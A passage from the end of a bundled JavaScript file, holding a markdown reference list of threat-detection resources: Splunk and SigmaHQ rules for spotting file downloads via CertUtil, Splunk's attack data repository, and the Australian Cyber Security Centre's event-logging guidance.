- [ESCU: Windows File Download Via CertUtil](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_file_download_via_certutil.yml)
- [splunk/attack_data](https://github.com/splunk/attack_data)
- [SigmaHQ threat hunting rules](https://github.com/SigmaHQ/sigma/tree/master/rules-threat-hunting)
- [SigmaHQ: Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml)
- [ASD's ACSC: Best practices for event logging and threat detection](https://www.cyber.gov.au/business-government/detecting-responding-to-threats/event-logging/best-practices-for-event-logging-and-threat-detection)
`;export{e as default};
//# sourceMappingURL=splunk-HdaA-RDn.js.map